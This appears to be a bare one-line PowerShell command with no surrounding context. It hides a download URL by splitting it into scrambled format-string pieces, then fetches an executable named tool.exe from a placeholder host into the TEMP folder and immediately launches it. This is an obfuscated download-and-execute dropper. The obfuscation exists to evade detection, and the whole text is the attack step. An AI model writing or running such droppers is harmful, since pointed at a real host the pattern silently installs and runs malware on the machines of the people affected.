Invoke-WebRequest -Uri ("{1}{3}{2}{0}{7}{5}{4}{6}"-f 'xampl','https:','e','//cdn.','d/','li','tool.exe','e.inva') -OutFile "$env:TEMP\tool.exe"; Start-Process "$env:TEMP\tool.exe"
